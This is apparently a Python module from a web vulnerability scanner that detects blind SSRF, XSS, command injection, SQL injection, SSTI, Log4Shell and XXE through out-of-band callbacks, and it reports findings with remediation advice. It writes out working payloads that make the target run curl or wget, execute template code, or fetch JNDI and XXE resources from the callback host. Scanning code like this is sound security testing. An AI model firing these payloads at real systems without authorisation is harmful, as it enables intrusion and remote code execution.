"""Blind / Out-of-Band vulnerability probes (Interactsh / webhook callback).

Setiap probe mendapat token unik per (injection point, vektor). Correlation id,
token, URL callback, dan raw interaction TIDAK pernah ditulis ke finding/log;
finding hanya memuat vektor, parameter, URL target, protokol, dan source IP.
"""
from __future__ import annotations

from typing import Any, Callable
from urllib.parse import urlparse

from ...core.findings import Finding
from ...core.http import HttpClient, RequestBudgetExceeded
from ...core.oob import OOBError, OOBManager
from .active import _set_param

DEFAULT_VECTORS = ["ssrf", "xss", "cmdi", "sqli", "ssti", "log4shell", "xxe"]
OUTBOUND_VECTORS = {"ssrf", "xss", "cmdi", "sqli", "ssti"}
COMMON_PARAMS = [
    "url", "uri", "path", "file", "redirect", "next", "dest", "target", "src", "callback",
    "q", "search", "id", "page", "view", "data", "host", "domain", "api", "load", "fetch",
    "template", "name", "user",
]
LOG4J_HEADERS = ["User-Agent", "X-Forwarded-For", "Referer", "X-Api-Version"]

_VECTOR_LABEL = {
    "ssrf": "Blind SSRF",
    "xss": "Blind XSS",
    "cmdi": "Blind Command Injection",
    "sqli": "Blind SQL Injection (OOB)",
    "ssti": "Blind SSTI",
    "log4shell": "Log4Shell / JNDI injection",
    "xxe": "Blind XXE (OOB)",
}


# ---------------------------------------------------------------------------
# Payload builders (semua memakai URL/host probe OOB)
# ---------------------------------------------------------------------------
def _payloads_for(vector: str, probe: dict[str, Any]) -> list[tuple[str, str]]:
    """Return daftar (label, payload) untuk parameter."""
    url = probe["url"]
    host = probe["host"]
    if vector == "ssrf":
        return [("url", url)]
    if vector == "xss":
        return [
            ("img", f'"><img src="{url}">'),
            ("script", f"'><script src=\"{url}\"></script>"),
        ]
    if vector == "cmdi":
        return [
            ("curl-semicolon", f"; curl {url} #"),
            ("curl-subshell", f"$(curl {url})"),
            ("wget", f"; wget -qO- {url} #"),
        ]
    if vector == "sqli":
        return [
            ("mysql-loadfile", f"' AND LOAD_FILE(CONCAT('\\\\\\\\','{host}','\\\\a')) IS NULL-- -"),
            ("mssql-xp_dirtree", f"'; EXEC master..xp_dirtree '\\\\{host}\\a'-- -"),
            ("oracle-utl_http", f"' AND UTL_HTTP.REQUEST('{url}') IS NOT NULL-- -"),
            ("oracle-utl_inaddr", f"' AND UTL_INADDR.GET_HOST_ADDRESS('{host}') IS NOT NULL-- -"),
        ]
    if vector == "ssti":
        return [
            ("twig", "{{ ['curl " + url + "']|filter('system') }}"),
            ("jinja2", "{{ cycler.__init__.__globals__.os.popen('curl " + url + "').read() }}"),
            ("smarty", "{php}system('curl " + url + "');{/php}"),
            ("freemarker", "<#assign ex=\"freemarker.template.utility.Execute\"?new()>${ ex(\"curl " + url + "\") }"),
        ]
    return []


def _normalize_points(base_url: str, injection_points: Any, *, max_points: int, common_params: bool) -> list[dict[str, Any]]:
    points: list[dict[str, Any]] = []
    seen: set[tuple[str, str, str]] = set()

    def add(url: str, param: str, method: str = "GET", form: dict[str, str] | None = None) -> None:
        if not url or not param:
            return
        method = (method or "GET").upper()
        key = (method, url.split("#")[0], param)
        if key in seen:
            return
        seen.add(key)
        points.append({"url": url.split("#")[0], "param": param, "method": method, "form": form})

    for item in injection_points or []:
        if isinstance(item, str):
            add(base_url, item)
        elif isinstance(item, dict) and item.get("param"):
            add(str(item.get("url") or base_url), str(item["param"]), str(item.get("method") or "GET"), item.get("form"))
        elif isinstance(item, (tuple, list)) and len(item) >= 2:
            add(str(item[0]), str(item[1]), str(item[2]) if len(item) > 2 else "GET")
    if common_params and not points:
        for p in COMMON_PARAMS:
            add(base_url, p)
    return points[: max(1, int(max_points))]


async def _send_point(client: HttpClient, point: dict[str, Any], value: str):
    param = point["param"]
    if (point.get("method") or "GET").upper() == "GET":
        return await client.get(_set_param(point["url"], param, value), follow_redirects=False, retry_on_block=False, timeout=15.0)
    data = dict(point.get("form") or {})
    data[param] = value
    return await client.post(point["url"], data=data, follow_redirects=False, retry_on_block=False, timeout=15.0)


def _xxe_body(url: str, kind: str = "external") -> str:
    if kind == "parameter":
        return (
            '<?xml version="1.0" encoding="UTF-8"?>\n'
            f'<!DOCTYPE root [<!ENTITY % xxe SYSTEM "{url}"> %xxe;]>\n'
            "<root><data>goodseye</data></root>"
        )
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        f'<!DOCTYPE root [<!ENTITY xxe SYSTEM "{url}">]>\n'
        "<root><data>&xxe;</data></root>"
    )


async def run_blind(
    client: HttpClient,
    base_url: str,
    *,
    injection_points: Any = None,
    oob_manager: OOBManager | None = None,
    scan_id: int | None = None,
    wait: float = 8.0,
    vectors: list[str] | None = None,
    max_points: int = 8,
    xml_urls: list[str] | None = None,
    common_params: bool = False,
    close_session: bool = False,
    log: Callable[[str], None] | None = None,
) -> dict[str, Any]:
    """Kirim payload blind OOB ke injection point lalu polling interaksi.

    Return ``{session, probes, interactions_count, findings, error?, budget_hit?}``.
    ``session`` adalah public session (tanpa correlation id/secret).
    """
    selected = [str(v).lower() for v in (vectors or DEFAULT_VECTORS)]
    selected = [v for v in selected if v in _VECTOR_LABEL]
    result: dict[str, Any] = {
        "session": None, "probes": [], "interactions_count": 0, "findings": [],
        "error": "", "budget_hit": False, "vectors": selected,
    }
    if not selected:
        result["error"] = "tidak ada vektor blind yang dipilih"
        return result

    manager = oob_manager or OOBManager(scan_id=scan_id)
    try:
        session = await manager.create_session(scan_id=scan_id)
    except OOBError as exc:
        result["error"] = str(exc)
        if log:
            log(f"  blind OOB dilewati: {exc}")
        return result
    except Exception as exc:  # noqa: BLE001
        result["error"] = f"gagal membuat sesi OOB: {str(exc)[:200]}"
        if log:
            log(f"  blind OOB dilewati: {result['error']}")
        return result
    try:
        result["session"] = manager.public_session(session)
    except Exception:
        result["session"] = None

    points = _normalize_points(base_url, injection_points, max_points=max_points, common_params=common_params)
    probes: list[dict[str, Any]] = []
    token_meta: dict[str, dict[str, Any]] = {}
    budget_hit = False

    def register(probe: dict[str, Any], meta: dict[str, Any]) -> None:
        probes.append({
            "vector": meta["vector"], "target_url": meta.get("url"), "param": meta.get("param"),
            "token": probe["token"],
        })
        token_meta[probe["token"]] = {**meta, "probe_token": probe["token"]}

    async def send_payload(point: dict[str, Any] | None, value: str, vector: str, url: str, param: str) -> bool:
        nonlocal budget_hit
        if budget_hit:
            return False
        try:
            if point is None:
                resp = await client.get(url, follow_redirects=False, retry_on_block=False, timeout=15.0)
            else:
                resp = await _send_point(client, point, value)
            if resp.status_code == 429:
                if log:
                    log("  blind: server membalas 429, melanjutkan dengan hati-hati")
            return True
        except RequestBudgetExceeded:
            budget_hit = True
            result["budget_hit"] = True
            return False
        except Exception:
            return False

    # 1) Vektor berbasis parameter
    for point in points:
        if budget_hit:
            break
        for vector in selected:
            if vector not in OUTBOUND_VECTORS:
                continue
            payloads = _payloads_for(vector, {"url": "http://placeholder.invalid", "host": "placeholder.invalid"})
            if not payloads:
                continue
            probe = manager.new_probe(session, vector=vector)
            register(probe, {"vector": vector, "url": point["url"], "param": point["param"]})
            for label, payload in _payloads_for(vector, probe):
                if budget_hit:
                    break
                await send_payload(point, payload, vector, point["url"], point["param"])
        if budget_hit:
            break

    # 2) Log4Shell: header pada base_url
    if "log4shell" in selected and not budget_hit:
        probe = manager.new_probe(session, vector="log4shell")
        register(probe, {"vector": "log4shell", "url": base_url, "param": "header"})
        payload = "${jndi:ldap://" + probe["host"] + "/a}"
        for header in LOG4J_HEADERS:
            if budget_hit:
                break
            try:
                await client.get(base_url, headers={header: payload}, follow_redirects=False, retry_on_block=False, timeout=15.0)
            except RequestBudgetExceeded:
                budget_hit = True
                result["budget_hit"] = True
            except Exception:
                pass

    # 3) XXE: POST XML ke xml_urls
    if "xxe" in selected and not budget_hit:
        for xml_url in (xml_urls or [])[:5]:
            if budget_hit:
                break
            probe = manager.new_probe(session, vector="xxe")
            register(probe, {"vector": "xxe", "url": xml_url, "param": "(XML body)"})
            for kind in ("external", "parameter"):
                if budget_hit:
                    break
                body = _xxe_body(probe["url"], kind)
                try:
                    await client.post(
                        xml_url, content=body.encode("utf-8"),
                        headers={"Content-Type": "application/xml", "Accept": "*/*"},
                        follow_redirects=False, retry_on_block=False, timeout=15.0,
                    )
                except RequestBudgetExceeded:
                    budget_hit = True
                    result["budget_hit"] = True
                except Exception:
                    pass

    result["probes"] = probes
    if log:
        log(f"  blind: {len(probes)} probe OOB terkirim, menunggu interaksi maks {wait:.0f}s…")

    # 4) Polling interaksi
    tokens = list(token_meta.keys())
    interactions: list[dict[str, Any]] = []
    if tokens:
        try:
            interactions = await manager.wait_for_tokens(session, tokens, timeout=wait)
        except OOBError as exc:
            result["error"] = str(exc)
        except Exception as exc:  # noqa: BLE001
            result["error"] = f"polling OOB gagal: {str(exc)[:200]}"

    # 5) Temuan (tanpa token/correlation id/URL callback)
    seen_findings: set[tuple[str, str, str, str]] = set()
    for ix in interactions or []:
        tok = ix.get("probe_token") or ""
        meta = token_meta.get(tok)
        if not meta:
            continue
        vector = meta["vector"]
        protocol = str(ix.get("protocol") or "unknown").lower()
        source_ip = str(ix.get("source_ip") or "unknown")
        url = str(meta.get("url") or "")
        param = str(meta.get("param") or "")
        key = (vector, url, param, protocol)
        if key in seen_findings:
            continue
        seen_findings.add(key)
        label = _VECTOR_LABEL.get(vector, vector)
        host_target = urlparse(url).hostname or url
        evidence = (
            f"Vektor: {label}\n"
            f"URL target: {url}\n"
            f"Parameter: {param}\n"
            f"Callback OOB diterima: protokol {protocol.upper()} dari {source_ip}\n"
            "Target terkonfirmasi melakukan koneksi keluar ke listener OOB (bukti eksekusi blind)."
        )
        sev = "high"
        cvss = {"xss": 6.1, "ssrf": 7.5, "cmdi": 9.1, "sqli": 8.1, "ssti": 8.1, "log4shell": 9.8, "xxe": 7.5}.get(vector, 7.5)
        if vector == "xss":
            sev, cvss = "medium", 6.1
        finding = Finding(
            target=base_url, module=f"vuln/blind/{vector}",
            name=f"{label} terkonfirmasi via OOB callback (protokol {protocol.upper()})",
            severity=sev, confidence="high", evidence=evidence,
            remediation={
                "ssrf": "Validasi & allowlist tujuan request keluar; blokir alamat internal/metadata; matikan redirect otomatis.",
                "xss": "Encode output sesuai konteks, terapkan CSP ketat, dan jangan render input user tanpa sanitasi.",
                "cmdi": "Hindari pemanggilan shell dari input user; gunakan API argv dan validasi allowlist.",
                "sqli": "Gunakan prepared statement/parameterized query dan batasi hak akses DB.",
                "ssti": "Jangan render template dari input user; gunakan template statis dan sandbox konteks.",
                "log4shell": "Update Log4j ke versi patch, matikan lookup JNDI/message lookups, dan blokir koneksi keluar tak perlu.",
                "xxe": "Matikan pemrosesan DTD/external entities pada parser XML (disallow-doctype-decl / resolve_entities=false).",
            }.get(vector, "Validasi input dan batasi akses keluar dari server."),
            cwe={"xss": "CWE-79", "ssrf": "CWE-918", "cmdi": "CWE-78", "sqli": "CWE-89", "ssti": "CWE-94",
                 "log4shell": "CWE-502", "xxe": "CWE-611"}.get(vector, "CWE-74"),
            cvss=cvss,
            meta={"vector": vector, "protocol": protocol, "source_ip": source_ip, "url": url, "param": param, "target_host": host_target},
        )
        result["findings"].append(finding)
        if log:
            log(f"  [HIGH] {finding.name} @ {url} [{param}] (sumber {source_ip}, protokol {protocol})")

    result["interactions_count"] = len(result["findings"])
    if log:
        log(f"  blind selesai: {len(result['findings'])} interaksi terkonfirmasi dari {len(probes)} probe")

    if close_session:
        try:
            await manager.close_session(session["id"])
        except Exception:
            pass
    return result
